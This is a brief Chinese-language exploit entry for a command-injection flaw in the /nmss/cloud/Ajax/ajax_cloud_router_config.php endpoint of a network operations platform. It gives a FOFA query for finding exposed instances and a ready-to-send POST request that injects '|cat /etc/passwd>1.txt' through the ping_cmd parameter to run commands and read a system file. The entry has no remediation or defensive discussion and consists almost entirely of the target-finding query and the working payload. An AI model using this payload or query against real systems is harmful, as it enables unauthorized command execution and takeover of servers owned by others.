# 全息AI网络运维平台ajax_cloud_router_config.php存在命令执行漏洞

全息AI网络运维平台 接口 /nmss/cloud/Ajax/ajax_cloud_router_config.php 存在命令执行漏洞，导致服务器沦陷。

## fofa

```yaml
"全息AI网络运维平台"
```

## poc

```yaml
POST /nmss/cloud/Ajax/ajax_cloud_router_config.php HTTP/1.1
host：127.0.0.1

ping_cmd=8.8.8.8|cat /etc/passwd>1.txt
```

![image.png](images/n4X2p202407190100660.png)